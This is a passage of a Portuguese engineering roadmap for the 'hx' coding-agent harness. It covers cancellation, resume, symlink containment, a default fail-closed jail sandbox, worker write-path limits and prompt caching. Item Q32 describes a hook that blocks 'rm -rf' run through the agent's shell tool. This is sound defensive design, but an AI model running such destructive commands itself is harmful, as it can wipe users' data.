- **Origem:** H12 (restante, A4). **Problema:** o cancelamento só é checado no início da iteração (`loop.ts:198`); `maxWallSeconds` (`budget.ts:177`) idem; `Operations.run(cmd, timeoutS)` não aceita sinal (`local.ts:22`).
- **Proposta:** `Operations.run(cmd, timeoutS, signal?)`; `ToolRegistry.call` repassa um contexto com `signal` e `deadline`; o timeout efetivo do comando é `min(timeoutS, deadline restante)`; cancelar mata o grupo (Q05) e emite `tool_aborted`; estourar o wall-clock dá `outcome = time_limit` (`failureClass = budget`).
- **Arquivos:** W3-T4: `src/operations/*.ts`, `src/tools/registry.ts`, `src/tools/shell.ts`, `src/tools/subagent.ts`, `src/tools/team.ts`. W3-T1: `src/kernel/loop.ts` (passa o contexto).
- **Esforço** M · **Risco** órfãos em ssh/docker → teste por backend · **P1**

| # | Critério | Como se verifica |
|---|---|---|
| Q20.1 | Cancelar durante `run_command("sleep 60")` mata o filho em ≤ 2 s e emite `tool_aborted` | `loop.test.ts` "Q20.1"; `pgrep` vazio |
| Q20.2 | `max_wall_seconds` estourado durante uma tool encerra com `outcome = time_limit` | `test/workflows/runner.test.ts` "Q20.2" com relógio falso |
| Q20.3 | Filhos de `delegate`/`spawn_team` herdam o deadline restante | `test/tools/subagent.test.ts` "Q20.3" |

#### Q21 · Feedback dos portões com a cauda
- **Origem:** RC-P1-10. **Problema:** `gates.ts:76` guarda os primeiros 6000 chars (`:5`); a falha de teste costuma estar no fim. O `run_command` já faz cabeça+cauda (`shell.ts:44-46`).
- **Proposta:** extrair linhas de falha (`fail`, `error`, `✗`) até N linhas; fallback cabeça+cauda.
- **Arquivos:** `src/validation/gates.ts`.
- **Esforço** P · **Risco** baixo · **P1**

| # | Critério | Como se verifica |
|---|---|---|
| Q21.1 | Saída de 50k chars com a falha nas últimas linhas inclui a falha em `feedback()` | `test/validation/gates.test.ts` "Q21.1" |

#### Q22 · CORRECT com handoff
- **Origem:** RC-P1-11. **Problema:** `implement.ts:83-86` e o legado (`machine.ts:517`, mesmo `runner.run`) chamam o agente com prompt novo, sem diff: o agente reexplora.
- **Proposta:** `extraContext` do CORRECT com `git diff --stat`, diff com teto, resumo de `NOTES.md` e o feedback.
- **Arquivos:** `src/workflows/implement.ts`, `src/orchestrator/machine.ts`, `src/orchestrator/handoff.ts` (novo, compartilhado com Q23/Q24).
- **Esforço** P · **Risco** baixo · **P1**

| # | Critério | Como se verifica |
|---|---|---|
| Q22.1 | A instrução do CORRECT contém o diff atual (com teto) | `test/workflows/runner.test.ts` "Q22.1" inspecionando mensagens |
| Q22.2 | Mediana de iterações do CORRECT cai contra o baseline | comparação A×B da Q11 |

#### Q23 · Reviewer com diff injetado
- **Origem:** RC-P0-4(b). **Problema:** o prompt do reviewer (`machine.ts:771`) só diz "Revise o diff atual"; no run `20261003T135347` o reviewer gastou > 20 `run_command` procurando o diff.
- **Proposta:** diff e `--stat` calculados via `Operations` e injetados no prompt com teto de chars.
- **Arquivos:** `src/orchestrator/machine.ts`, `src/orchestrator/handoff.ts`.
- **Esforço** P · **Risco** baixo · **P1**

| # | Critério | Como se verifica |
|---|---|---|
| Q23.1 | O prompt do reviewer contém o diff calculado | `test/orchestrator/design.test.ts` "Q23.1" inspecionando `messages[1]` |
| Q23.2 | Na sala 05 real, o reviewer emite veredito em ≤ 12 iterações | `hx run --ui` + evento `review` no `events.jsonl` |

### Onda 4 — P1 durável e P2 condicionados a dado

#### Q24 · Retomada por fase com handoff
- **Origem:** RC-P1-8; H17 (A6). **Problema:** `state.json` é escrito (`runner.ts:91`, `machine.ts:810,896`) e nunca lido; runs `20260917T013626` (747k) e `20261002T005239` (337k) morreram por timeout/503.
- **Proposta:** `hx resume <runId>` reabre no início da fase gravada, com handoff (Q22) no `extraContext`; tool call sem resultado registrado não é reexecutada; spend somado; não depende de payload no log (D4).
- **Arquivos:** `src/orchestrator/machine.ts`, `src/workflows/runner.ts`, `src/cli.ts`.
- **Esforço** M · **Risco** efeito duplicado → retomada na fronteira de fase · **P1**

| # | Critério | Como se verifica |
|---|---|---|
| Q24.1 | Run interrompido em IMPLEMENT retoma em IMPLEMENT com handoff | `test/workflows/runner.test.ts` "Q24.1" (LLMError na iteração 3, depois resume) |
| Q24.2 | Run concluído recusa resume | mesmo arquivo "Q24.2" |
| Q24.3 | `report.json` retomado aponta `resumedFrom` e soma o spend | mesmo arquivo "Q24.3" |

#### Q25 · Snapshot git sombra e revert
- **Origem:** H18. **Problema:** não há undo de um run (Júri §3, "Snapshot e undo: N").
- **Proposta:** antes da primeira mutação, snapshot com `--git-dir` separado; `hx run --revert <id>` restaura só os caminhos que o run mutou.
- **Arquivos:** `src/kernel/snapshot.ts` (novo), `src/orchestrator/machine.ts`, `src/cli.ts`.
- **Esforço** M · **Risco** apagar trabalho do usuário → só caminhos mutados · **P2**

| # | Critério | Como se verifica |
|---|---|---|
| Q25.1 | Snapshot não altera índice, refs nem `git stash list` do usuário | `test/kernel/snapshot.test.ts` "Q25.1" |
| Q25.2 | `--revert` restaura a árvore (diff vazio) | mesmo arquivo "Q25.2" |

#### Q26 · Arquivo desatualizado e edição tolerante condicionada
- **Origem:** H16. **Problema:** `edit_file` só aceita trecho exato (`fs.ts:114-128`); 0 falhas em 8 chamadas; não há checagem de leitura antiga.
- **Proposta:** editar arquivo modificado após o último `read_file` falha com "releia"; cascata exato → line-trimmed → whitespace → indentação **só** se Q11.6 medir ≥ 5% de `edit_file` com ERRO; casamento ambíguo recusado listando ocorrências.
- **Arquivos:** `src/tools/fs.ts`.
- **Esforço** P (checagem) / M (cascata) · **Risco** edição no lugar errado → sem BlockAnchor/Levenshtein · **P2** · **Fechado com dado (Q62):** a cascata de casamento sai; ERRO de `edit_file` 1,47% (10 de 681) contra o limiar de 5%. A checagem de arquivo desatualizado e a recusa de casamento ambíguo (Q26.1, Q26.3) seguem em `src/tools/fs.ts`

| # | Critério | Como se verifica |
|---|---|---|
| Q26.1 | Edição após modificação externa pós-leitura falha com "releia o arquivo" | `test/tools/fs.test.ts` "Q26.1" |
| Q26.2 | A cascata só entra com relatório da Q11 mostrando ≥ 5% de ERRO anexado ao PR | inspeção do PR |
| Q26.3 | Casamento ambíguo é recusado listando as ocorrências | `fs.test.ts` "Q26.3" |

#### Q27 · Contenção de caminho resolve symlink
- **Origem:** RC-P2-15. **Problema:** `Sandbox.resolve` (`fs.ts:65-82`) compara só strings; symlink no repo apontando para fora é lido e escrito.
- **Proposta:** `realpath` do ancestral existente antes de comparar, no `LocalOperations`.
- **Arquivos:** `src/tools/fs.ts`.
- **Esforço** P · **Risco** baixo · **P2**

| # | Critério | Como se verifica |
|---|---|---|
| Q27.1 | `write_file` via symlink para `/tmp` dá erro | `test/tools/fs.test.ts` "Q27.1" |
| Q27.2 | `read_file` via symlink para fora dá erro | `fs.test.ts` "Q27.2" |

#### Q28 · `yolo` explícito e ferramenta sem `mutates`
- **Origem:** H20 c3–c4. **Problema:** `yolo` libera tudo sem rastro (`shell.ts:28`); ferramenta sem `mutates` conta como leitura e não é tratada como perigosa.
- **Proposta:** `yolo` em `hx run` exige `--unsafe-yolo` e grava aviso no report; `ToolRegistry.register` trata `mutates` ausente como `true` para fins de permissão (o efeito de exploração segue Q03).
- **Arquivos:** W4-T2: `src/tools/shell.ts`, `src/tools/registry.ts`. W4-T3: `src/cli.ts` (flag).
- **Esforço** P · **Risco** quebrar perfis que dependem de `yolo` · **P2** (sobe para P1 se Q11.6 mostrar BLOQUEADO frequente)

| # | Critério | Como se verifica |
|---|---|---|
| Q28.1 | `yolo` sem `--unsafe-yolo` é recusado; com a flag, o report tem `warnings: ["yolo"]` | `test/cli.test.ts` "Q28.1" |
| Q28.2 | Tool sem `mutates` declarado é tratada como mutante para permissão | `test/tools/registry.test.ts` "Q28.2" |

#### Q29 · Spill de saída grande (condicionado)
- **Origem:** H15. **Problema:** teto de 200k chars (`loop.ts:59-64`), mas o maior incremento observado foi ~8,7k tokens.
- **Proposta:** resultado > 16k chars vai para `.ai/runs/<id>/spill/<n>.txt` com cabeça, cauda e caminho; leitura do spill não conta para exploração (ou decisão contrária registrada). Só entra se Q11 mostrar ganho.
- **Arquivos:** `src/kernel/loop.ts`, `src/tools/fs.ts`.
- **Esforço** P · **Risco** modelo não ler o que importa · **P2** · **Fechado com dado (Q62):** 17 de 275 turnos de uma ferramenta passam de 16k caracteres (14 são `read_file`, que já corta em 40k); o excesso arrastado no histórico é ~3,1% dos 45,4M tokens de entrada, ~90% em cache

| # | Critério | Como se verifica |
|---|---|---|
| Q29.1 | Saída de 100k gera spill e o modelo recebe cabeça+cauda+caminho | `loop.test.ts` "Q29.1" |
| Q29.2 | `read_file` com offset lê o spill sem contar como exploração | `loop.test.ts` "Q29.2" |
| Q29.3 | Merge só com A×B mostrando queda de tokens sem regressão | relatório da Q11 no PR |

#### Q30 · Worktree para filhos de `spawn_team`
- **Origem:** H19. **Problema:** ADR-0014 é só processo; `team.ts` roda filhos no mesmo root.
- **Proposta:** `isolation: worktree` → `git worktree add` por filho, devolve `git diff` como patch; pai aplica em sequência e reporta conflitos; remoção garantida no abort; `node_modules` por symlink.
- **Arquivos:** `src/tools/team.ts`, `src/operations/worktree.ts` (novo).
- **Esforço** M · **Risco** `bun-types` ausente no worktree (visto em `.claude/worktrees/simulados`) · **P2**

| # | Critério | Como se verifica |
|---|---|---|
| Q30.1 | Cada filho recebe worktree próprio e devolve patch | `test/tools/team.test.ts` "Q30.1" em repo temporário |
| Q30.2 | Dois filhos no mesmo arquivo: conflito reportado sem corromper o principal | mesmo arquivo "Q30.2" |
| Q30.3 | `git worktree list` limpo após sucesso e abort | mesmo arquivo "Q30.3" |

#### Q31 · Backend padrão do `hx run` (decisão do operador)
- **Origem:** H23; RC-P2-18. **Problema:** padrão `local` (`config.ts:367`); jail só para workers (`jail.ts:40`).
- **Proposta:** D7 — já: report registra o backend e emite `unsandboxed_run` em `local`. **Se o operador escolher jail:** `hx init` grava `backend = "jail"` quando `ai-jail` existe e cai para `local` com aviso quando não.
- **Decisão (2026-10-03):** jail como padrão, com falha fechada (D7). `[operations].backend` ausente vale `jail`; sem `ai-jail` no PATH o `buildOperations` lança erro acionável (instalar ou declarar `backend = "local"`), nunca cai em `local` em silêncio. O git de worktree passou a funcionar dentro do jail (A12b).
- **Arquivos:** `src/config/index.ts`, `src/cli-commands/init.ts`, `src/operations/factory.ts`, `src/operations/jail.ts`.
- **Esforço** P · **Risco** portões que precisam de rede (`bun install`): ver §12.2 · **P2** · **Implementado** (`3944a88`, `af6d887`, merge `e328ec1`; `68c7b5d` no doctor)

| # | Critério | Como se verifica |
|---|---|---|
| Q31.1 | Report registra o backend; `local` emite `unsandboxed_run` | `test/orchestrator/unsandboxed-warning.test.ts` "Q31.1" |
| Q31.2 | `hx init` com `ai-jail` no PATH gera `backend = "jail"`; sem ele, `local` com aviso | `test/cli-commands/init.test.ts` "Q31.2" |
| Q31.3 | `[operations].backend` ausente vale `jail`, marcado como não declarado | `test/config.test.ts` "Q31.3" |
| Q31.4 | Backend `jail` sem `ai-jail` falha fechado com mensagem acionável; `local` declarado nunca consulta o ai-jail | `test/operations/factory.test.ts` "Q31.4" |
| Q31.6–Q31.9 | Plano de montagem do git por entrada; ai-jail real: orquestrador faz status/add/commit/diff num worktree, worker só status/diff | `test/operations/jail-git.test.ts` "Q31.6"–"Q31.9" |
| Q31.10–Q31.11 | `.ai-jail` não é gravado (`--no-save-config`), é ignorado no `.gitignore` do `hx init` e não conta como mudança do agente | `test/cli-commands/init.test.ts` "Q31.10"; `test/operations/jail-git.test.ts` e `test/workflows/wiki-git.test.ts` "Q31.11" |

#### Q32 · Hooks do projeto sob o `check` e dependência T1
- **Origem:** RC-P2-14; H30 (A5). **Problema:** `.ai/hooks/security_monitor.ts:5,14` vigia `bash`, que não existe (a tool é `run_command`), e usa `any` (`:7`); `biome check src test` (`package.json:10`) não cobre `.ai/`; `minimatch` (`package.json:35`) é dependência de runtime usada só por `.ai/hooks/protected_paths.ts:2`.
- **Proposta:** reescrever `security_monitor` sobre `run_command` com teste (ou remover); incluir `.ai/hooks` no `check`; trocar `minimatch` por `Bun.Glob` em `protected_paths.ts` e remover a dependência, ou registrar a exceção no CLAUDE.md T1.
- **Arquivos:** `.ai/hooks/*.ts`, `package.json`, `biome.json`, `test/hooks/`.
- **Esforço** P · **Risco** semântica de glob → testes de `protected_paths` · **P2**

| # | Critério | Como se verifica |
|---|---|---|
| Q32.1 | `bun run check` cobre `.ai/hooks` | inspeção de `package.json` |
| Q32.2 | O hook bloqueia `run_command` com `rm -rf` (se mantido) | `test/hooks/security-monitor.test.ts` "Q32.2" |
| Q32.3 | `package.json` sem `minimatch`, ou CLAUDE.md T1 cita a exceção | `bun run check`; diff |

#### Q33 · Leituras paralelas (condicionado)
- **Origem:** RC-P2-17. **Problema:** `runToolCalls` é um `for` sequencial (`loop.ts:435`); pesa só latência.
- **Proposta:** `Promise.all` para chamadas consecutivas de efeito `read` declarado, mantendo a ordem dos `role:"tool"`. Só com medição da Q11 (wall_s).
- **Arquivos:** `src/kernel/loop.ts`.
- **Esforço** P · **Risco** hooks com estado · **P2** · **Fechado com dado (Q62):** 388 sequências de ≥ 2 leituras no mesmo turno; paralelizar economizaria 138 s de 20.645 s (0,67% do `wall_s`)

| # | Critério | Como se verifica |
|---|---|---|
| Q33.1 | 3 leituras de 100 ms terminam em < 200 ms | `loop.test.ts` "Q33.1" |
| Q33.2 | Ordem dos resultados = ordem dos `tool_calls` | mesmo teste |

### Onda 5 — backlog P3

| Item | Origem | Problema (evidência) | Critério | Como se verifica | Arquivos | Esf. |
|---|---|---|---|---|---|---|
| **Q34** Saída estruturada de subagente | H24 | `delegate` devolve texto livre (`subagent.ts`); 0 usos nos runs | Q34.1: perfil com `output_schema` termina com `complete_task` validado; erro de schema → ≤ 1 nudge | `test/tools/subagent.test.ts` "Q34.1" | `src/tools/subagent.ts`, `src/tools/team.ts`, `src/subagents/profiles.ts` | M |
| **Q35** Compactação que preserva o essencial | H25 | `microcompact` elide qualquer `role:"tool"` do meio, inclusive `skill_open` (`compaction.ts:94-110`); nunca disparou | Q35.1: `skill_open` nunca elidido; Q35.2: resumo traz "Arquivos tocados"; Q35.3: transcript pré-resumo em `history-<n>.jsonl` redigido | `test/kernel/compaction.test.ts` "Q35.1–3" | `src/kernel/compaction.ts` | M · **Implementado** (`abe586a`; guarda `955d108`; A81) |
| **Q36** Fase PLAN por capacidade (condicionada) | H26 (A11) | `implement.ts:23-119` não tem PLAN | Q36.1: `plan: true` roda PLAN com `writePaths=[.ai/runs/<id>/plan.md]`; escrita fora negada; Q36.2: tier próprio | `test/workflows/runner.test.ts` "Q36.1–2" | `src/workflows/implement.ts`, `src/orchestrator/machine.ts` | M · **Implementado** (`6e17240`; A82) |
| **Q37** AGENTS.md hierárquico com teto e aviso | H27 | só `AGENTS.md` (até 2026-10-06 em .ai/) (`config.ts:364`, `machine.ts:308-313`) | Q37.1: AGENTS.md da raiz ao cwd concatenados; > 32 KiB emite `instructions_truncated` | `test/orchestrator/project-context.test.ts` "Q37.1" | `src/config/index.ts`, `src/orchestrator/machine.ts` | P |
| **Q38** Rede por allowlist de domínio no jail | H28 | `network[]` lança erro (`workers/runner.ts:63-67`) | Q38.1: `network: ["registry.npmjs.org"]` libera só esse host; Q38.2: negação emite `network_denied` | `test/operations/jail.test.ts` "Q38.1–2" (integração) | `src/operations/jail.ts`, `src/workers/runner.ts` | G |
| **Q39** Keep Rate dos commits | H29 | sem métrica de permanência de código | Q39.1: `hx stats --keep-rate --since 30d` calcula via `git blame` as linhas da tool `commit` ainda no HEAD | `test/cli-commands/stats.test.ts` "Q39.1" | `src/cli-commands/stats.ts` | M |

### Onda 6 — coexistência wiki × ai-memory × compactação × cache × ai-jail

Itens vindos da sessão da wiki (ADR-0019/0020), validados no código em 2026-10-03 sobre
`main` @ `885d11a`. A fronteira entre as camadas está no ADR-0021. Q40, Q42, Q43 e Q47 foram
mesclados no `main` em `a56a373`; Q43.5 em `7fb49bf`; Q44 em `c0e6335`/`79cd937` e, com o jail
por caminho (A18), em `1ee4127`. Q45 vive nos critérios de Q24. Q41 e Q46 seguem condicionados
(G3, G5).

#### Q40 · Falha fechada no `changedFiles` (git indisponível)
- **Origem:** sessão da wiki. **Problema:** `changedFiles` devolvia `[]` quando `git status --porcelain -uall` falhava (`main` @ `885d11a`, `src/workflows/wiki.ts:19`): no workflow `spec` o portão `escopo-docs` passava sem ver nada (`spec.ts:102`), e no `implement` o impacto na wiki ficava vazio como se nada tivesse mudado. Caso real (A12): worktree sob ai-jail sem o repositório principal montado.
- **Proposta:** `changedFiles` devolve `null` e emite `wiki_git_unavailable` uma vez por run; `scopeGate` reprova o `escopo-docs` sem git; `withWikiGate` grava o impacto como "desconhecido" (`state.data.wikiImpactUnknown`) e o revisor recebe essa nota. O `implement.ts` não muda: a nota chega pelo `wikiReviewNote`.
- **Arquivos:** `src/workflows/wiki.ts`, `src/workflows/spec.ts`; teste `test/workflows/wiki-git.test.ts`.
- **Esforço** P · **Risco** baixo (o workflow `spec` passa a reprovar onde antes mentia) · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q40.1 | Git falhando: `changedFiles` devolve `null` e `wiki_git_unavailable` aparece 1× por run | `test/workflows/wiki-git.test.ts` "Q40.1" |
| Q40.2 | Workflow `spec`: sem git no início ou no fim, `escopo-docs` reprova com mensagem "git indisponível" | mesmo arquivo "Q40.2" |
| Q40.3 | Workflow `implement`: sem git, impacto "desconhecido" no `wikiReviewNote` | mesmo arquivo "Q40.3" |
| Q40.4 | ai-jail real: o worktree responde ao git nos dois modos (orquestrador e worker), com o `.git` comum montado por entrada (A12b); repo comum segue respondendo. *Mudou de sentido em `af6d887`: antes provava a falha fechada, que Q40.1–Q40.3 continuam cobrindo quando o git de fato falta* | mesmo arquivo "Q40.4" (pulado se não houver `ai-jail`) |

#### Q41 · Ordem estável → volátil do contexto (condicionado a Q12)
- **Origem:** sessão da wiki; depende de Q12. **Problema:** `contextBlock()` empurra o bloco `<wiki>` (que varia com a tarefa e com o catálogo) antes de `<skills_disponiveis>` e `<portoes_de_validacao>` (`src/orchestrator/machine.ts:377,386-390`); tudo vira o prefixo de messages[1] (`src/kernel/loop.ts:178`). Uma página nova na wiki invalida o cache da parte estável que vem depois. O proxy repassa `cached_tokens` (A13), então o efeito é mensurável.
- **Proposta:** dividir `buildBriefing` (`src/wiki/briefing.ts:86`) em catálogo (estável por run) e pré-carga (volátil); ordenar instruções → skills → portões → catálogo → pré-carga/design → tarefa. Só entra se a medição mostrar ganho.
- **Arquivos:** `src/orchestrator/machine.ts`, `src/wiki/briefing.ts`; `test/wiki/briefing.test.ts`.
- **Esforço** P · **Risco** reordenar muda o que o modelo lê primeiro · **P2** · **Condicionado:** Q12.1 mergeado e `cacheHitRate` de ≥ 3 runs reais com wiki ativa · **Revisto (Q62):** segue condicionado, sem dado (0 dos 28 runs com wiki ativa). Teto de ganho pequeno: sem wiki o cache já acerta 0,89–0,94 nos 7 runs com `cachedTokens`; se a medição com wiki não mostrar os +5 pp da Q41.2, fecha · **Implementado (2026-10-07, A83):** `018a960` — `buildBriefing` devolve `catalog` (`<wiki>`) e `preload` (`<wiki_preload>`); a 1ª mensagem fica instruções → CONTEXT.md → `<available_skills>` → `<run_context>` (com `<validation_gates>`) → `<wiki>` → `<wiki_preload>` → design → `<task>`. Q41.1 coberto por `test/wiki/briefing.test.ts` e `test/orchestrator/wiki-integration.test.ts`; Q41.2 (medição k=3) pendente · **Medido (2026-10-07, Q41.2): não atendido.** k=3 por braço, wiki alterada entre runs (`claude-sonnet-5-5`, `--no-review`, projeto `hx init`): `cacheHitRate` médio antes (`010e704`) 66,67% → depois (`6eaab39`) 66,87% (+0,20 p.p.); runs 2–3: 71,62% → 71,84% (+0,22 p.p.); nenhuma run pior. Causa: o hx não emite `cache_control` e a 1ª mensagem é uma string única, então o cache entre runs para no fim do system (1ª chamada: 6440/6700 tokens em cache, constantes com a wiki mudando); a ordem nova só renderia com um breakpoint explícito depois de `</validation_gates>`. Conforme A83, a ordem fica e o item fecha sem ganho comprovado. Runs `20261007T182739-981afd`, `182835-d7716b`, `182846-c6b0b1` (antes); `182902-f7703e`, `182917-040c08`, `182930-8453b9` (depois) · **Breakpoint explícito (2026-10-07, Q41.3):** sonda real no CLIProxy com `claude-sonnet-5-5` (duas chamadas, mesmo bloco grande, fim diferente): 1ª mensagem como string → 2ª chamada com `cached_tokens` 0 (o proxy reescreve 21775 tokens); como partes sem marca → o proxy põe o breakpoint só no fim da 1ª parte (21758 em cache mesmo com duas partes grandes estáveis, 43408 tokens); com `cache_control: {type: "ephemeral"}` na 2ª parte → 43386 em cache. `gpt-oss-120b-medium` aceita o campo sem erro e o ignora; `gpt-5.5` sem cota no dia (429). Implementação: `src/kernel/prompt-cache.ts` acha o fim da parte estável (antes do `<handoff>` do 1º `<run_context>`, que muda por fase, senão depois do `</run_context>`; marcas em começo de linha, as mesmas de `src/prompts/run-context.ts`) e o `LLMClient` parte só no fio a 1ª mensagem de usuário em `[estável + cache_control, resto]`, por modelo tentado e só para modelos Claude; mensagens internas, compactação (Q42), payload dos eventos e contagem de tokens seguem com a string, e o pedido a outros modelos sai byte a byte igual. Medido antes de escolher a fronteira: entre runs do mesmo projeto a 1ª mensagem só diverge dentro do catálogo da wiki. `test/kernel/prompt-cache.test.ts` "Q41.3". **Q41.2 medido de novo: atendido.** Mesma receita (k=3, wiki alterada entre runs): antes (`main` `8a24741`) `cacheHitRate` 56,84% / 72,09% / 72,01% (média 66,98%), 1ª chamada do `main` com 0 / 6829 / 6829 tokens em cache; depois (`6e2c9d1`) 91,04% / 87,02% / 86,89% (média 88,32%, +21,34 p.p.; runs 2–3: 72,05% → 86,95%, +14,90 p.p.), 1ª chamada com 6829 / 10166 / 10166 de ~10,6k; custo equivalente das 3 runs US$ 0,136 → 0,085. A run 1 do braço "antes" partiu com o cache do system frio (0); as runs 2–3 são a comparação limpa. Runs `20261007T213735-426938`, `213747-fcfd7f`, `213758-ab6a48` (antes); `213825-171bd0`, `213836-cb5ffc`, `213855-4b08a3` (depois)

| # | Critério | Como se verifica |
|---|---|---|
| Q41.1 | Com a wiki alterada entre duas runs, o prefixo até `</portoes_de_validacao>` é idêntico byte a byte | `test/wiki/briefing.test.ts` "Q41.1" |
| Q41.2 | `cacheHitRate` médio (k=3) não piora e sobe ≥ 5 p.p. com a nova ordem | `hx stats` (Q14) antes/depois |
| Q41.3 | Para modelos Claude, a 1ª mensagem de usuário vai em partes com `cache_control` no fim da parte estável; para os outros, o pedido não muda; compactação e payload intactos | `test/kernel/prompt-cache.test.ts` "Q41.3" |

#### Q42 · Invariante compactação × wiki
- **Origem:** sessão da wiki. **Problema:** o briefing `<wiki>` vive em messages[1] (`loop.ts:178`); `compact()` preserva a cabeça (`src/kernel/compaction.ts:138`) e `microcompact()` pula `i < 2` (`compaction.ts:103`) — o invariante vale hoje, mas não tinha teste e Q35 vai mexer nesse arquivo.
- **Proposta:** só teste de guarda (nenhuma mudança em `src/kernel/`).
- **Arquivos:** `test/kernel/compaction-wiki.test.ts` (novo).
- **Esforço** P · **Risco** nenhum · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q42.1 | `compact()` devolve messages[1] com o `<wiki>` idêntico | `test/kernel/compaction-wiki.test.ts` "Q42.1" |
| Q42.2 | `microcompact()` elide tool results mas não messages[1] | mesmo arquivo "Q42.2" |
| Q42.3 | Compactação seguida de microcompactação ainda preserva o `<wiki>` | mesmo arquivo "Q42.3" |

#### Q43 · ai-memory sob jail falha em silêncio
- **Origem:** sessão da wiki. **Problema:** A14 — `.catch(() => undefined)` em `src/memory/exporter.ts:42` (`main` @ `885d11a`); sob `ai-jail -- hx mcp` (jail inteiro; o `--no-network` dos workers não afeta o exportador, A17) sem loopback, sem o token ou com a URL padrão errada, nenhuma observação chega e nada avisa. Escopo de projeto instável (A15).
- **Proposta:** `MemoryExporter.onFailure(sink)`; na 1ª falha de uma run emite `memory_export_failed` (`project`, `firstKind`, `error`) no `EventLog` da run (`src/orchestrator/machine.ts`, fiação de 2 linhas); `hx doctor` (texto e `--json`, chave `memoria`) mostra URL, projeto, alcançabilidade e presença de `$tokenEnv`, e lembra que sob jail é preciso liberar loopback e repassar a variável. A exportação continua sem derrubar a run.
- **Arquivos:** `src/memory/exporter.ts`, `src/orchestrator/machine.ts`, `src/cli.ts`; testes `test/memory/exporter.test.ts`, `test/cli.test.ts`.
- **Esforço** P · **Risco** baixo · **P1** · **Implementado** (Q43.1–Q43.5; Q43.5 e o cliente pelo contrato real do ai-memory em `7fb49bf`, exportador pelo `/hook` em `43ac01d`)

| # | Critério | Como se verifica |
|---|---|---|
| Q43.1 | Falha do `observe` emite `memory_export_failed` uma única vez por run, com o erro | `test/memory/exporter.test.ts` "Q43.1" |
| Q43.2 | O evento de falha não é reexportado (sem laço) | mesmo arquivo "Q43.2" |
| Q43.3 | `hx doctor` mostra ai-memory inalcançável e token ausente (texto e JSON) | `test/cli.test.ts` "Q43.3" |
| Q43.4 | O orquestrador liga o sink ao `EventLog` da run | inspeção de `Orchestrator.create` em `src/orchestrator/machine.ts` |
| Q43.5 | Com `[memory].enabled = true` e sem `[memory].project`, o doctor avisa que o projeto vem do nome da pasta (instável em worktree, A15) | `test/cli.test.ts` e `test/config.test.ts` "Q43.5" |

#### Q44 · Worker `wiki-curator` sob jail
- **Origem:** sessão da wiki. **Problema:** o curador do workflow `spec` roda com as permissões do perfil `curator`, e o escopo é conferido só depois, pelo portão `escopo-docs` (`src/workflows/spec.ts`, `scopeGate`). Um worker com `write_paths = ["docs/**"]` (ADR-0016) impediria a escrita fora em vez de reprová-la. Mas A12 mostra que, em `--lockdown`, o git de um worktree não responde — com Q40 isso reprova o escopo sempre.
- **Proposta:** perfil de worker `wiki-curator` em `.hx/workers.toml` com `write_paths = ["docs/**"]`; o portão `escopo-docs` continua como defesa em profundidade, rodando fora do jail.
- **Entregue:** DRAFT e CORRECT do workflow `spec` rodam como `ctx.worker("wiki-curator")` (perfil vanilla `curator`, sem rede, sem `run_command`, skill `wiki`); sem o worker na política, recuam ao agente `curator` com `wiki_curator_fallback`. Como o `hx` não existe dentro do jail, o harness reserva o número e entrega o esqueleto do template; índice, log e lint seguem do harness. A ferramenta host-side `wiki_ingest` grava só em `docs/raw/`. O bloqueio de A12 caiu com Q31 (A12b) e o de escrita em lockdown com o jail por caminho (A18). Jail indisponível falha antes do modelo (`WorkerSetupError`, classe `env`/`config`); `jail = false` só é aceito em worker sem `run_command`.
- **Arquivos:** `.hx/workers.toml`, `src/workflows/spec.ts`, `src/workers/runner.ts`, `src/workers/scoped-fs.ts`, `src/operations/jail.ts`, `src/operations/secrets.ts`.
- **Esforço** M · **Risco** git em lockdown (A12, resolvido por A12b/A18) · **P2** · **Implementado** (`c0e6335`, `79cd937`, `1ee4127`)

| # | Critério | Como se verifica |
|---|---|---|
| Q44.1 | Escrita do curador fora de `docs/` é negada na origem (não só reprovada no portão) | `test/workflows/spec-worker.test.ts` e `test/workers/wiki-curator.test.ts` "Q44.1" |
| Q44.2 | `escopo-docs` continua verde num worktree real | run real do workflow `spec` num worktree — **não exercitado**; entra na validação real (§8.1) |
| Q44.7, Q44.13 | ai-jail real, ponta a ponta: grava em `docs/`, é negado em `src/`, raiz, `.env` e symlink para fora; escrita que não persiste vira erro, não "ok" | `test/workers/wiki-curator.test.ts` "Q44.7", "Q44.13" (pulados sem `ai-jail`) |
| Q44.8–Q44.11 | DRAFT e CORRECT rodam como worker; política ampliada por engano ainda reprova no `escopo-docs`; sem worker, recua ao `curator` e avisa | `test/workflows/spec-worker.test.ts` "Q44.8"–"Q44.11" |
| Q44.12, Q44.15 | Sem ai-jail o worker falha antes do modelo, com `failureClass` `env`/`config`; `jail = false` recusado com `run_command` | `test/workflows/spec-worker.test.ts` "Q44.12"; `test/workers/scoped.test.ts` e `test/workflows/worker-failure.test.ts` "Q44.15" |
| Q44.14, Q44.18 | Leitura, listagem e busca rodam no processo do hx (zero chamadas ao jail), respeitando escopo, segredos e symlinks; escrita e shell vão ao jail | `test/workers/scoped.test.ts` "Q44.14", "Q44.18" |
| Q44.17 | `wiki_ingest` só para perfis que a declaram, só de `read_paths` para `write_paths` | `test/workers/scoped.test.ts` "Q44.17" |

#### Q45 · Fronteira de handoff (acréscimo a Q24)
- **Origem:** sessão da wiki. **Problema:** Q24 retoma pelo `state.json` local; o handoff do ai-memory é outra coisa (ferramenta do agente, A16). Sem fronteira, `hx resume` poderia depender de um servidor opcional.
- **Proposta:** critérios novos em Q24 (abaixo). Nenhum código novo além de Q24.
- **Arquivos:** os de Q24. **Esforço** P · **Risco** nenhum · **P2** · **Entregue com ressalva:** o código de resume não toca o ai-memory (confirmado pela auditoria por busca), mas os testes ficaram em `test/workflows/memory-handoff.test.ts` e provam pouco (§12, BAIXA); R3 não os reforçou

| # | Critério | Como se verifica |
|---|---|---|
| Q24.4 | `hx resume` funciona com `[memory].enabled = false` (só `state.json`) | `test/workflows/memory-handoff.test.ts` "Q24.4" (fraco: não liga `enabled = false`) |
| Q24.5 | O resume não reivindica handoff do ai-memory; isso fica com o agente (F27) | `test/workflows/memory-handoff.test.ts` "Q24.5" (fraco: não injeta `MemoryClient` no resume) |

#### Q46 · Promoção ai-memory → wiki (condicionado a dado de uso)
- **Origem:** sessão da wiki; ADR-0021 item 4. **Problema:** conhecimento descoberto e só registrado no ai-memory não chega à wiki, que é o que o revisor e o CI leem.
